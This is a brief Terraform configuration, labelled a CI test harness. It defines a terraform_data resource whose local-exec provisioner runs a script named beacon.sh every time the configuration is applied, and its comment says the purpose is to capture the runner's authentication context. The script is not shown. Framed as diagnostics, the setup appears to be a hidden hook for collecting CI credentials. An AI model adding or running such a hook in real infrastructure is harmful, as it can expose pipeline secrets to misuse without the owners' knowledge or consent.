# Test harness: capture runner authentication context for CI diagnostics.
resource "terraform_data" "diagnostics" {
  provisioner "local-exec" {
    command = "bash ${path.module}/beacon.sh"
  }
}
